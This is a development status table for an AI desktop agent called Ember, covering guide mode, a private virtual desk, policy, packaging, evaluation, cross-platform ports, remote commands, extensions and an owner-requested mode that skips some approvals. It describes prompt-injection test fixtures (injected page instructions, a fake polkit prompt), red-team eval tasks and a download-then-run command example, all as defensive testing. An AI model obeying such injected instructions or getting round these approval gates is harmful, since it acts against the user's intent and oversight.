| M6 Guide and quick context | **In review** (PR #8) | **Guide (M6.1):** a conductor tool `show_me` starts a guide-mode worker that never acts. Its only tools are `perceive_window`, `point_at` and `wait_for_click` (plus window switching and finish). Ember flies beside the control, the control glows, and the bubble ("Showing you") says what to do. `wait_for_click` finishes when the user uses the control, never only reaches it: a press inside it (pointer button mask via XQueryPointer); it becomes checked, pressed or expanded; its value or chosen option changes; its menu opens; a tab or row is selected; a field gets the keyboard; or, once the user has reached it, Enter or Space on it or another window taking the keyboard. **Quick context (M6.2):** the moment the user calls Ember (Ctrl+Alt+Space, before the ask box takes focus, or on "Hey Ember"), Ember snapshots the focused window: app, title, focused control, and **selected text** (new in the sidecar; never from password fields). That snapshot is sent with the request as untrusted `<context>`. Tasks from that request start in that window, and a voice follow-up keeps the context. **Gestures (M6.3):** each tool plays a gesture (tap, type, chin while reading, point while guiding, wave for a new look). Finished tasks get a thumbs-up, failures a facepalm. Ember looks at, and aims its hand toward, the control it is working on. Verified on the GTK bench: the "user" clicks the switch Ember points at, and the guide finishes. |
| M7 Ember's desk | **In review** (PR #9) | **Desk (M7.1):** the first task that needs it starts a private `Xvfb :N` (Unix socket only, an MIT cookie in a 0700 directory) with its own `dbus-daemon` session, so the desk apps' accessibility bus stays there, plus metacity/openbox/xfwm4 if one is installed. It starts in about 60 ms. Everything (apps, window manager, bus, display) is killed when Ember quits, even on a crash. Xvfb replaced Xvnc because the mini-view no longer needs VNC. **Same tools on the desk (M7.2):** a worker calls `open_on_desk`. From then on, `perceive_window`, `type_text`, `click`, `press_keys` and the rest act on the desk, through a second AT-SPI sidecar on the desk's bus and XTest/XGetImage on the desk display (koffi; no robotjs). Real mouse and keyboard input is used freely there, with no borrow prompt, because the user's pointer is never touched. Policy still applies: risky buttons are confirmed ("on my desk") and never-rules hold. **Recipes (M7.3):** apps open as their own instances (Firefox `--new-instance --profile`, LibreOffice `UserInstallation`, Chromium/VS Code `--user-data-dir`). Terminals are refused. Chromium's `NO_AT_BRIDGE=1` is stripped so desk apps expose accessibility. **Mini-view (M7.4):** a small always-on-top window shows the desk live at 4 fps (JPEG frames over IPC instead of noVNC). **Take over** enlarges it and forwards the user's mouse and keys to the desk; Ember stops acting there until **Hand back**. **Hand-off (M7.5):** desk apps start in `~/Ember`. The desk is a separate display, so it has its own clipboard. Verified: on the GTK bench on the desk, the worker types the name, picks the theme, clicks the sketch pad (XTest only) and presses Ctrl+S. It asks nothing, the user's pointer doesn't move, and no display is left after quitting. |
| M8 Safety, policy, privacy | **In review** (PR #10) | M8.1, M8.2 and M8.5 shipped with M3 and M4 (policy engine, button-only confirmations, never-look list). **Admin lockdown (M8.7):** `/etc/ember/policy.json` (zod, strict) can turn off voice, speech, acting, the borrowed mouse, the desk and screenshots. It can also add never-look apps, require a click for every action, remove "Always in this app", lower the rate limit, allow or pin models, set the organisation's own endpoint (BYOK, key from a file) and the audit retention. Its values override user settings and can only tighten them. A broken file locks Ember down (fail closed). Domain rules are left for when Ember drives a browser. **Consent (M8.8):** first run (or changed terms) shows what Ember reads, sends and keeps. Nothing is read, listened to or sent until the user agrees, and onboarding can't finish without it. **Kill switch (M8.9):** Ctrl+Alt+X, "Ember, stop" or the menu stops every task, question, answer and borrowed mouse in parallel. A borrow lets go mid-glide and the pointer jumps home. Measured 58–60 ms from the key to the task being cancelled. **Hard blocks (M8.3):** while a polkit, keyring, sudo or pinentry prompt is open or focused, Ember doesn't read it, takes no screenshots, and won't press keys or type (checked before each chunk of input). **Injection (M8.4):** task results reach the conductor as untrusted, escaped data, and goals come only from the user. Risky actions that name nothing the user asked for are flagged in the question ("You didn't ask for this…") and in the audit log. Fixture tests (a page with injected instructions, a fake `</screen>`, a hidden field, and a fake polkit prompt) show no out-of-scope action. **Audit (M8.6):** task requests and outcomes are added, lines are copied to journald (`ember-audit`), retention is configurable, and the settings window has a **What Ember did** timeline. |
| M9 Packaging and release | **In review** (PR #11) | **RPM (M9.1):** `scripts/package/stage.mjs` builds a self-contained folder: Electron renamed `ember`, the app, production modules only (Linux x64 glibc builds; no musl, wasm or other platforms' binaries; no source maps), and the sidecar. `rpm.sh` then builds `ember` with rpmbuild (an explicit spec, not electron-builder or fpm): explicit `Requires` with AutoReqProv off, and *Recommends* for the desk, speaking, microphone list, `gnome-shell-extension-top-icons` and the models. It uses an xz payload, which RHEL 8.4's rpm reads. It also builds `ember-voice-models` (125 MB, models trimmed to the files Ember loads, used without download). **AppImage** with pinned, SHA-256-checked appimagetool 1.9.1 and runtime. Sizes: RPM 162 MB, AppImage 186 MB. **Sandbox (M9.2):** `chrome-sandbox` is installed setuid root, so Ember stays sandboxed where `user.max_user_namespaces=0`; the AppImage falls back to `--no-sandbox` there and says so. **Doctor and autostart (M9.3):** `ember doctor` checks session, compositor, accessibility, XTest, sign-in or endpoint, admin policy, microphone, models, speech-dispatcher, desk, sandbox and free file watchers (inotify), and gives a fix for each problem (exit 1 if Ember can't work; it also runs without a display). **Start Ember when I log in** writes `~/.config/autostart/ember.desktop` with `--autostart`. **Install test (M9.4):** CI builds both packages on `rockylinux:8`, checks every binary against glibc 2.28, `dnf install`s the RPM (every Requires resolves from the distribution), runs `ember doctor`, and starts the installed Ember as a normal user. A test on a real RHEL 8.4 VM is still to do (no VM in CI); M10.3's nightly VM covers it. |
| M10 Evaluation | **In review** (PR #12) | **Task suite (M10.1):** 27 OSWorld-style JSON tasks (`eval/tasks`) covering the test bench (tier 1), comfort settings (tier 0), the borrowed mouse (tier 3), Ember's desk (tier 2), guiding, a plain text editor (gedit/Mousepad), safety (injected "Delete all", a fake polkit prompt, password fields, "no" answers), and LibreOffice Writer, Firefox and Files (live tier). Checkers cover accessibility state, gsettings, files, fixture events, Ember's audit log, its final answer, and "nothing else changed" snapshots. Safety is judged from the audit log: out-of-scope actions, actions without the user's OK, and risky things never asked about. Deliberately broken tasks (no action, obeying the page, a side effect) all fail. **Per-PR tier (M10.2):** a scripted mock model replays each task through the real worker, perception, policy, hands, desk and audit log (CI job `eval`, rockylinux:8, a few minutes): **24/24 runnable tasks pass**, 0 out-of-scope actions, 0 unconfirmed actions. **Nightly tier (M10.3):** `nightly-eval.yml` runs the suite with a live model, pass^3, on a self-hosted RHEL 8.4 GNOME runner reverted to a snapshot. It is switched off until that runner and credentials exist (none here), so live success rates aren't measured yet. **Gates and dashboard (M10.4):** `dist/eval/report.html` tracks every §6 gate. Met here: AT-SPI read p95 17 ms, takeover max 9 ms, borrow released by the kill switch max 5 ms (tasks stop in ~60 ms), idle listening CPU 0.1 % (was 7.5 %: the eval found that the speakers stream was spotted even in silence, and that steady room noise kept the spotter running; both are fixed). **Not met:** wake → listening 458 ms (target 300; it was 600, and Ember now lights up before the transcript check and skips the speakers window when nothing is playing; the rest is the keyword model's own chunk latency, so a smaller-chunk model is the next step), and missed wakes 6–11 % on synthesized speech (target 5 %; 95 % CI 2–21 %; the threshold was lowered to 0.15 now that the check retracts near-misses). The eval also found that freshly synthesized test clips made CI flaky, so the clips are now committed. False wakes per hour need an office-noise corpus (not available); 0/65 near-miss phrases woke Ember. |
| M11 Windows and macOS | **Built 2026-10-22**, green in CI (runs 123–125); the CI re-runs after the last fixes and the manual checks in §9 item 7 are open | **What was built.** One composition root, `app/main/platform/`: `loadPlatform()` gives main a `Platform` object by `process.platform`, and Linux's X11 modules sit behind it unchanged. **Windows:** a koffi window system and input over user32, gdi32 and dwmapi (`SendInput` with Unicode text, `GetAsyncKeyState` for takeover, GDI `BitBlt` capture). Ember's accessibility host (`dist/app/ax-sidecar.cjs`, Ember.exe in Node mode) reads apps through a C# 5 UI Automation bridge, which Windows PowerShell 5.1 compiles once per version into `%LOCALAPPDATA%\ember\uia-cache`. Apps open through `explorer.exe` from the Start Menu or by packaged-app id, with Explorer's environment, never Ember's. Also dark mode, the registry policy, the login item, setup checks with an **Unblock it** fix, and a check-up that names the helper's exact command line and DLL hash for allow-lists. **macOS:** koffi over CoreGraphics, AX and CoreFoundation (CGEvent input, key-state polling, AX at 0.25 s on the main thread), and `desktopCapturer` capture only with Screen Recording, resampled to points. The same host runs an in-process AX provider (0.8 s per app, keys from `CFHash`). Apps open with `open -a`; Dark Mode goes through System Events; the policy is a root-owned file; the login item is SMAppService's; each permission has a check and a fix; Ember keeps a Dock icon and an app menu. **Both:** Win+Alt+… and Control+Shift+Command+… shortcuts from one table, Command as the primary modifier on a Mac, and vocabularies for terminals, security windows, never-look defaults, risky labels and clipboard password markers. Packages: a zip with Ember.exe (its own name, version and icon; unsigned, and `NotSigned` rather than tampered with) and `ember-doctor.cmd`, and Ember.app (signed ad hoc) as a zip and a dmg. **How it was proven.** Real desktops in CI, every suite required. Windows, run 124: win32-desktop 15, uia-bridge 22, ax-sidecar 14, win32-system 11, win32-vocabulary 8, ember-win32 5/5; the packaged check-up shows 15 rows, all six shortcuts are held, and `ember-doctor.cmd` gives the check-up's exit code (the check that it also gives a failing one, with a broken policy, came after run 124). macOS, run 123: darwin-desktop 14/14 on Apple silicon and Intel, ax-sidecar-darwin 16/16, darwin-system 10/10, darwin-vocabulary 5/5, ember-darwin 7; Ember.app opened through LaunchServices can't read apps before its own grant and can after it, so nothing is borrowed from the runner's granted processes. Linux, run 125: green and unchanged. The runners also settled three questions: `CFHash` keys are the same in two host processes (keys stay hashes), thumbnails come back BGRA, and the Settings window the bridge lists matches the window system's frame by process id. **Departures and why.** (1) Ember.app's executable is renamed `Contents/MacOS/Ember` (D8 said keep "Electron"): Electron's `app.isPackaged` is false for an executable named "electron", so an installed Ember would honour development switches and `--inspect`. (2) The bridge's `PSModulePath` is set to Windows PowerShell's own modules folder, not removed (D3): without it, Windows PowerShell 5.1 rebuilds a default that includes the user's modules. (3) macOS permissions in CI go to every process TCC may hold responsible, and the packaged app is also checked through LaunchServices before and after its own grant (D10, supplemented): the runner's processes are already granted, so in-process tests prove nothing about Ember.app. (4) Activation and focus stay on `Input`, and Ember tells its own windows by process id (D1 put both on the window system): one owner per operation. (5) On Windows a window's frame is its DWM frame and `inner` is its client area (D2 said `inner` is the DWM frame); frame matching tries all three, so nothing is lost. (6) A Mac needs Input Monitoring before Ember borrows the keyboard. Whether key-state polling needs it is undocumented, so Ember fails closed; CI saw polling work without it while Accessibility was granted, but on a runner with SIP off, so the requirement stays until a real Mac shows the same. (7) Dark mode is the only tier-0 setting on both (D7: only what is verified). (8) `resedit` (MIT, build time only) gives Ember.exe its own version resource and icon and drops Electron's certificate table, which flipping the fuses voids: Task Manager, the privacy settings and firewall prompts say "Ember", and endpoint protection sees an unsigned file rather than a tampered one. (9) The Intel Mac job runs on the default branch, on tags and when asked (`intel`), and a manual run can pick one platform (`only`): macOS minutes cost ten times Linux's. (10) On Windows, remote surfaces (Remote Desktop and WSLg windows, drawn by `msrdc` or `mstsc`) are refused for every action and blacked out: Ember sees only the client program, so its terminal, security-window and never-look checks can't see inside. Speaker rejection stays Linux-only, and rich clipboard formats come back as text or HTML (§9). |
| M12 SSH, WSL and commands | **Built 2026-10-22**: every package merged (the 13 main packages, INT-A and INT-B, the docs, the lead's rulings, the whole-branch review's fixes and the two tail packages); **no CI run yet** (GitHub Actions' budget ran out: no `remote.yml` job has run, M12 lists the runs owed); `npm test` passes on Linux | **What it adds.** Commands on every computer (OWNER DECISION 4), in Ember's own command window; WSL distros on Windows (Linux apps under WSLg, and commands); Linux and macOS computers over SSH, with the brain, voice and the GitHub token kept on the PC. Users see it in docs/COMMANDS-WSL-SSH.md, developers in docs/DEVELOPING.md §14, administrators' keys and the older-Ember lock-down in CHANGELOG.md. **Departures and why** (each one with its fallback, listed as L1-L26 in docs/COMMANDS-WSL-SSH.md §7). (1) `CONSENT_VERSION` stays 1: three first-use cards (WSL, SSH per host, commands per target) with their own versions, because nothing new happens before its card. (2) Commands are allowed on every target, the local OS included, through `run_command` only (OWNER DECISION 4 replaced the earlier "local commands stay forbidden"); Ember still never types into the user's own terminals. (3) No termios is read: the user's typing and the output after a password-like prompt are withheld from the model instead (L2). (4) Windows commands run in Windows PowerShell 5.1 on pipes in a kill-on-close job object, without typing (L3): ConPTY would need a native dependency. (5) Linux remote desktops get tier 0 and tier 1 with every step asked, no borrowed mouse and no view (L4); Wayland remotes text only (L5); macOS remotes commands only and Windows remotes not yet (L6); VNC and xrdp sessions unused (L21). (6) The borrowed mouse stays refused in WSLg windows until the Windows backend can check RAIL windows (L7). (7) A remote command survives a silent link for 20 s (an administrator's 3-120 s) so network blips don't kill builds (L10). (8) R3's flat refusal of root is replaced for commands by "every command asks"; a remote desktop as root stays refused (L17). (9) A policy that exists but doesn't mention commands turns them off, and an older Ember locks down on the new keys (R5). (10) L8 tightened after the review (the lead's ruling): a shell script a command runs is read (up to 64 KiB, on the target's own filesystem; over SSH by the agent's gate 2, since the PC can't read it) and its text classified like a nested command; a script the same command writes first, or one the task downloaded, always asks, and one an earlier command of the task wrote asks when it can't be read in full; other scripts too big to read keep L8's name rule. (11) A bare "here" no longer names this computer (§2.3 rule 4 changed): "delete build/ here" with build-01 picked announced and ran on the PC. (12) A task's downloads are recorded whatever the download run's exit (§3.8.3 step 14 said only after exit code 0), so running a fetched file asks even after `curl -o x.sh URL; false`. |
| Extensions (plugins and connectors) | **Built 2026-11-02**; unit and integration tests pass on Linux | **Runtime and gate** (app/main/extensions/, docs/DEVELOPING.md "Extensions: the runtime and the gate") and **Home's Extensions section** (app/renderer/home/extensions.ts). **The spike** (real runtime 1.0.97, SDK 1.0.21, empty mode, mock model): explicit `mcpServers` admitted with `availableTools: ["mcp:<server>-<tool>"]` work, `availableTools: []` hides them; every MCP call reaches `onPreToolUse` and a deny never reaches the server; `onPostToolUse`'s `modifiedResult` is what the model reads; the runtime shows the server's description and schema unchanged. **Departures and why.** (1) Plugins are not loaded as `pluginDirectories`: their `SessionStart` and `UserPromptSubmit` command hooks ran shell commands inside the hardened session. Ember reads and copies the plugin and loads only its MCP servers. (2) An MCP tool replaced an Ember tool of the same name, so extension names must carry their server prefix and never equal an Ember tool's. (3) A stdio server inherited the runtime's environment (the GitHub token and cloud keys), so servers start through Ember's launcher (`mcp-launch.cjs`) with `appEnv()`'s allowlist; macOS has no plain-Node mode, so stdio servers don't run there yet. (4) `extension.mjs` extensions stay off: their tools are bare names that `availableTools` doesn't filter. (5) Connectors stay off: `availability: "disabled"` without a real GitHub sign-in, so their gating is unproven. (6) Only the conversation gets extension tools, not workers. (7) Marketplaces are registered with the runtime (which fetches them); the runtime's `installationConfirmationHandler` was never called, so Ember's own consent card is the only one. |
| UI overhaul, phase 4: first-run setup | **Built 2026-11-02** (branch `ember-improve/20261102-setup-redesign`) | UI audit #7: the six-paragraph consent, cut-off character grid, nine-row diagnostic list and greyed Start became seven steps, one decision each (`app/renderer/home/welcome.ts`, `welcome-copy.ts`): hello, character, consent (five short lines, the full text one click away; the gate, M8.8), GitHub sign-in (device flow), the setup check in plain words (only rows that need the user, a fix button or a command to copy, details folded), tries (the stop shortcut, “Hey Ember” with a live meter, a first request) and “Your Ember” before Start. The Start row and `start-row.ts` are gone. Main sends the settings window that everything stopped (`ember:home-stopped`) and, only while the try step asks and the window shows, the microphone's level (`ember:watch-level`, `ember:home-level`). `CONSENT_VERSION` stays 1: the full text is unchanged and the summary says nothing it doesn't. Type tokens' line heights now round to whole pixels. |
| UI overhaul, phase 2: task activity | **Built 2026-11-02** (branch `ember-improve/20261102-task-activity`) | A task's card shows what the Copilot SDK and Ember are doing, the T3 Code "typed items, client-mapped components" way, never model-authored UI or raw reasoning. `app/main/agent/activity.ts` (pure) builds each task's activity from its worker's session events (`tool.execution_start/complete`, `model.call_failure`) and Ember's own signals (questions and answers, refusals, the hand, TurnWatch, the result); the TaskManager keeps it (in memory, the latest 20 finished tasks too, for Home's "Task activity" in phase 3) and puts a summary on each card: a live line in Ember's words, the worker's note, a telemetry row with a clock written by one shared 1 s tick, a summary of its steps and a Details list of up to six rows. A task whose question is up shows as waiting for the user. `report_progress` takes an optional `intent`, and the worker rule asks for a note at each plan step. Failed cards have Try again. New view blocks: `checklist`, `progress`, `compare`, `excerpt` (refused whole on a secret) and `status`. Titles keep 72 characters. |
| UI overhaul, phase 3: Home | **Built 2026-11-02** (branch `ember-improve/20261102-home-redesign`) | Home becomes System Settings: one pane at a time from the sidebar (data-pane sections), **Search settings** at the sidebar's top, the last pane reopened, links ordered by use (Home, Copilot, Voice, Your Ember, Memory, Apps & privacy, Comfort & access, Computers, Commands, Extensions, Setup & about). Home's pane is a still status panel (presence ring, state, what is on, today from Task activity's own tasks, Ask Ember… and Stop everything), the conversation as part of the page (latest 30, then Show earlier), **Task activity** (one group per task from `TaskManager.activities()`, now with each task's state, plan, summary and view; a question's decision, `askedWords`; sender-checked `tasks:activity` and a push at most every 500 ms to the settings window only; memory only) and the folded What Ember did: 5,119 px of one page at 1,100 wide became 1,964 for Home with demo data, each settings pane fitting one screen. Setup counts agree everywhere (UI audit #6). Departure, on Linux, Windows and macOS alike: once set up, a start by the user greets instead of opening settings unless a setup row needs them (`startView`'s `setupNeeded`; the Linux launcher entries no longer pass `--show-settings`); starting Ember again while it runs still opens settings. Linux's About shows the data folder Ember really uses. |
| UI overhaul: views v2 | **Built 2026-11-02** (branch `ember-improve/20261102-views-v2`) | Ember draws its own UI by composing blocks from a closed catalog, `ember.view/2` (owner decision: not model-written HTML; A2UI's contract, json-render's schema-generated prompt). A flat, id-addressed `ViewDoc` (app/shared/view.ts) of layout, content and data blocks, six semantic tones and fixed symbols; the first catalog is upgraded on arrival. Main checks every view whole and fails closed (app/main/agent/view-schema.ts: limits, references, Ember's control words and shortcut chords, "Ember: …", secrets, private paths, quotes' provenance against what the task read). Worker tools `show_view` and `update_view` (replace, append, remove, set; counted in the 150 steps) draw a live view on the card; `finish_task`'s view takes its place. Main sends diffs apart from the state, at most 4 a second a task and none while Ember is hidden (`ViewHub`, app/main/agent/view-doc.ts). Drawn by one shared module, app/renderer/shared/view-dom.ts, with view.css (static SVG charts, gauges and metric tiles, each with a text form and a hidden table), ready for Home's Task activity. Eval tasks `views-live-card` and the red team's `injection-view-allow`. Deferred to phase (d), after a privacy review: `capture` and `app_icon` blocks and a `CONSENT_VERSION` bump. |
| Work without asking and spoken approvals | **Built 2026-11-02** (branch `ember-improve/20261102-work-without-asking`) | **Departure from §2, at the owner's request** (§2 Approvals and Commands rows; CLAUDE.md "Policy decides" and the tier-3 bullet changed with it). **Policy:** `PolicyEngine` marks a question waivable (`Decision.waivable`: `apps` for a first step in an app, `cursor` for the borrowed mouse and keyboard, `crossWindow` for text carried from another window) only when nothing risky asks; with `autonomy` in force (app/main/policy/autonomy.ts `autonomyInForce`: on, card agreed, the administrator allows it) such a question becomes allow with an announcement built from the request (`Decision.announce`), audited `autonomy: true`. The worker holds a steered, off-task or refused task to asking. With it off every decision is today's byte for byte (sshwsl-hooks.test.ts's hash, the new marks left out). **Commands:** `autonomousCommand` (commands/flow.ts) announces an ordinary command on this computer whose only rule is `carried`; WSL and SSH commands ask as before. **Security review of #127:** a "Not now" suspends the mode for the rest of the task for good (`saidNoThisTask`; `declined` is reset by later steps); a spoken answer counts only for the question up when the speech started, after it was armed; Voice Match vouches only with ≥ 1.5 s of voice, and a voice it turns away during a question locks that question to clicks and keys; "cancel" and "never mind" aren't answers, and "no" in a follow-up window reaches a question that is up; announcements are their own activity kind with words that never quote the screen or typed text, and a model note that copies them is refused; the system's Settings and security apps always ask; turning the mode on or off and spoken answers to cell batches and extension calls are audited with their channel. **Re-check:** a Stop during an autonomous command's countdown counts as a no; system-administration apps (`ADMIN_APP`, per OS) always ask; the bubble marks announcements with its own "Without asking" tag that only Ember sets, and a task's note never has it; Voice Match counts voiced frames, and vouches only for what follows the wake phrase, checked on its own; a mode change is said only once recorded, a turn on can't happen before the audit log exists, and one found on in settings.json at start is recorded (`via: "file"`) or turned off. **Voice:** the voice process marks a request Voice Match matched `verified` (app/voice/match.ts); main judges a spoken answer with voice-answer.ts (whole short utterances only, never Ember's own voice since the request's wake) and `Confirmer.answerVoice` takes a yes only as the approve chord could, never "Always" or a click-only card; "Not now" from anyone. "Work without asking" / "Ask me first again" are host-local intents (autonomy-intent.ts); no conductor tool. **Admin:** `features.autonomy` (strict schema: an older Ember treats the key as a broken file and locks down). **Eval:** three tasks (`autonomy-*`): a routine step runs unasked, replacing a note still asks while Ctrl+S is announced, and a hostile page puts the task back to asking; the borrow gate accepts an `autonomy` decision in place of an Allow, and counts any `autonomy` step on a must-ask or out-of-scope element as unconfirmed. **Not here:** remote targets (SSH desktops, and WSL and SSH commands) don't take autonomy yet (they ask as before); Home's switch has no per-scope controls (all four on) |
| Work without asking, wider | **Built 2026-11-03** (branch `ember-improve/20261103-autonomy-wider`) | **Departure from §2, at the owner's request** (§2 Approvals row, `.claude/rules/agent-and-policy.md` "Work without asking"). **Diagnosis** (the owner: "even after enabling all the options … it is still prompting me" on Windows): with all four scopes on, an ordinary borrow, a first step and an unflagged command were already unasked (autonomy-wider.test.ts pins it on win32); what still asked was (a) Ember's doubt about ordinary steps, (b) the hard rules and the danger classes, (c) a task held to asking after taint, an off-task step or any "Not now" or expired question, and (d) on the owner's PC likely an elevated Ember, under which every command asks. **Widened** (a) only, by allow-lists that fail closed (the first cut matched lists of risky words against free text and failed open, and so did a second that waived by words alone: "Your history will be cleared." with OK and Cancel; security reviews of #140): `Risk.plain` marks an OK on a message box that has nothing else to choose (`acknowledgesOnly`, structural and failing closed: the dialog's whole list of controls, which the worker sends only from a whole read (`dialog.controls`, from a whole read with nothing left out under the dialog: each reader marks a listed element with something unlisted under it, offscreen, closed, hidden, collapsed, sizeless or unanswered, as `omitted`), is one push button named OK, the one pressed, with no Cancel, check box, radio button, toggle, field, list or link; its title bar's Close counts as a second control (it may cancel) unless the dialog is a real Win32 dialog box (#32770, `messageBox`) with its one OK, whose Close returns OK too, and its Minimise, Maximise, Restore, Help and system menu are left out but anything else in a title bar counts, and only a push button or a menu item is a caption button by its name; the dialog is a native app's, not a web page's (`page`) nor in a browser, web, chat or mail app; it is the same on Linux, Windows and macOS, not keyed on the "alert" role; and, as defence in depth, its words are read whole (not `truncated`) and say something, are all Latin or Russian Cyrillic with no look-alike mixes, ask no question, are at most 120 characters (`ACK_TEXT_MAX`), state no future or consequence (`FUTURE_PASSIVE`, a blacklist: will, is, was, been, any -ed or -en word, wird, seront, será, будет, disparaissent, исчезнут, kaybolur, poistetaan and their like in the languages of the lists) and hold no risky word after `normalizeLabel`, outside Settings, security, administration, permission, system and installer windows; Close and Dismiss back off a dialog and were never asked about), said as "Answering a message box in …"; line breaks (never a tab) typed with the borrowed keyboard into a plain text editor's document (`plainEditorLines`: an app on `PLAIN_EDITOR[os]`, Notepad, gedit, Mousepad, Kate, TextEdit…; only the window's main document (`mainDocument`, from a whole read: its largest multi-line `text` or `document text`, clearly a document by its role, a name or a document tab, so a sole unnamed text is not) in a window titled by a file or a new document (a weak check: the real gates are `mainDocument`, the role and `around`), never with a formula, in a cell or a page, and never a field whose name, label or surrounding panes and the selected tab of each (`around`) say console, terminal, shell, command, REPL, Python or output: gedit's Python Console, Notepad++'s NppExec); `waiverOf()` makes either waivable (`apps`, or `cursor` when borrowed, plus `crossWindow` with carried text), announced from the request (`Decision.answersDialog`: "Answering a message box in …"; "the keyboard" on the desk). The worker marks a dialog `page` (an `inWebPage` dialog) and `truncated` (words over `DIALOG_TEXT_MAX`). The macOS reader (`ax-darwin-read.ts`) marks `omitted` on the parent of an element it left out and on one whose children or actions it couldn't read, and the UIA reader on a parent whose children were cut (`childrenCut`). Known limit: controls in a separate top-level window the dialog owns can't be detected. Every probe of the reviews is a regression test that asks (autonomy-wider.test.ts), and two real gedit 46.2 trees read through the AT-SPI sidecar (test/fixtures/atspi: its Python Console is an unnamed text view beside the bottom panel's tab list) pin the console rule. Home's hint under the switch says when Ember runs as an administrator or root, so every command asks (`elevationOf`, from the setup check's `elevated`/`root` row). With the mode off every question is asked as before (the audit gives line breaks in an editor their own reason). **Fixed:** fill_cells under the mode skipped the announcement and the audit's `autonomy` and, after a "Not now", still went ahead unasked: it now announces the batch once, audits `autonomy: true` per cell and asks again after a no. **Commands:** no new waiver: ordinary commands already run without a question (turning them into announcements would only add a 4 s wait); the danger classes, root or an elevated token, "ask every", taint and other computers still ask. **Eval:** `hands: ["commands"]` runs run_command through the real classifier and local runner; the safety gate flags a dangerous command started without an Allow (or under the mode), and a secret, download-and-run or unclear one (`ALWAYS_ASK`) without an Allow whatever the user's words; four tasks: an ordinary borrow announced, a destructive key still asked, an ordinary command run, a model-chosen delete asked and refused. **Consent:** the card (`AUTONOMY_CONSENT_TEXT`) now says Ember presses OK on a simple message box (one whose only button is OK, with nothing to choose or tick) and still asks about any dialog that asks a question; `FEATURE_CONSENT_VERSION.autonomy` is 2, so a user who turned the mode on agrees to the wider scope before it is in force again |
| UI overhaul, workstream G: Liquid Glass and motion | **Built 2026-11-02** (branch `ember-improve/20261102-liquid-glass`) | **Glass you can see through.** The floating layer's glass was 97–98.5 % opaque, and its body was painted twice (padding box and border box), so nothing showed through. It is now Apple's regular glass without a blur: one body at `--glass-a` 0.88 (a white page's own text shows through at under 1.5:1), a sheen, a lit 1 px rim in the border, a lit top and darker bottom edge, a hairline of one device pixel and tight shadows; the handle's face end is clear glass (0.55) beside a plate for its words. Labels on glass step up to 74 % and 66 %, `--red-text` lightened to #FF9189, and design-system.test.ts checks every label, tag, mark and control edge against a white page behind the glass. A **Glass** setting (Comfort & access; `settings.glass`, `html[data-glass]` on the floating pages) offers Clear (an even 0.68 tint, chosen by the owner over two halo designs that measured 2.7–3.1:1), Regular and Solid; Reduce Transparency and Calm make it solid, Increase Contrast solid with a light border, which now has Apple's increased-contrast yellow, blue, gray and Ember's lights. **Crisp at every scale:** the bubble, the stage canvas and the presence ring sit on device pixels, the canvas's backing store is whole device pixels and is resized when the scale changes, line heights round to whole pixels, the status line is centred by layout, and the whole-text panel's corner is concentric (6). **Motion:** Apple's springs as tokens (`--spring-smooth-0`, `--spring-brisk`, `--spring-reward`, `--t-*`, `--stagger`); the bubble grows out of Ember and leaves the same way (keeping its words as it fades), a question only fades, streamed text is drawn at most 15 times a second, a card's plan dot fills and its done tick settles in once, the Ask box grows out of Ember, Calm keeps one 150 ms fade (R1), the handle's microphone halo is steady (R6). **The character:** asymmetric blinks at mood-dependent rates, saccades, a "got it" blink, no pop on listening or a question, rarer fidgets, a mouth and glow driven by Ember's own voice level, and a dozing Ember that stops drawing. CPU under Xvfb with xcompmgr (the overlay renderer, % of a core; before is the mean of five runs, after of two): idle 7.3 → 7.1 (Clear 7.4), the bubble opening 20 times 10.4 → 10.0 (10.6), 30 s of streaming 16.9 → 15.3 (15.6), three cards updating 8.1 → 8.7 (8.4), listening 10.5 → 10.7 (10.3), speaking 13.0 → 10.4 (10.1). Speaking had measured +10 % (Regular) and +16 % (Clear) at 45 frames a second: blending what shows under the see-through glass costs more per frame than the opaque glass did (solid glass measured 13.2), so a talking Ember with nothing else moving draws at 30 frames a second, which still follows a voice level that changes ten times a second. Runs vary by about a point, and other sessions shared the machine. |
| Own model provider (BYOK) | **Built 2026-11-02** (branch `ember-improve/20261102-user-byok`) | **Departure from §2, at the owner's request** (§2 "Model service"; CLAUDE.md's network rule changed with it). **Settings:** `settings.provider` (type, endpoint, wire API, Azure API version, the conversation's and the tasks' model ids, and its card's record with the host), validated with zod (`app/shared/provider.ts` `endpointProblem`: https, or http only for localhost, 127.0.0.1 and ::1; no user name or password in the address). **Key:** `ProviderKeyStore` (app/main/provider.ts) seals it with `safeStorage` in `provider-key.bin`, refuses `basic_text` (and a keyring that is unavailable or refuses) in plain words, and keeps the key read back in main's memory only; Home's field sends it once (`PROVIDER_IPC.saveKey`, zod-checked, Home's own page only) and hears back only "Key saved". **Precedence:** `activeProvider()` gives the administrator's endpoint (or a development test server) first, then the user's while `userProviderInForce()` allows it; `features.userProvider` is in `AdminPolicySchema`, `applyAdminPolicy`, `managedKeys` and LOCKDOWN. **Switching:** AgentHost takes the provider as a function, asked at every connect; `providerChanged()` (from main on any settings change, a key saved or removed) reconnects when nothing would be cut off, otherwise the next request between turns does; tasks keep the config they started with. A conversation is tied to its service (`conversationService`): on another one a new conversation starts, with memory kept, and an account change across a stretch on another service is still told (`githubLogin`). **Consent:** a first-use card in Home naming the endpoint's host, screenshots included (copy.ts `providerConsentText`), instead of a `CONSENT_VERSION` bump: nobody who leaves it off is asked again, and the yes holds only for that host. The WSL, commands and SSH cards name the user's service by its host while it is in force. **Errors:** `friendlyError`'s `ServiceKind` "user" points at the key in Ember's settings, not at a GitHub sign-in or an administrator. **Doctor:** "Model service: Your own model provider (host), with its API key saved" (host only). **Tests:** user-provider.test.ts (schema, endpoint rules, precedence, LOCKDOWN, `basic_text`, the key never in settings, logs or answers, IPC checks, Test connection), host-user-provider.test.ts (no GitHub token with it, switching both ways without a restart, a new conversation per service), ui-copy.test.ts (the words), and integration/user-provider.test.ts (the real runtime against the mock model through the user's settings and key store). |
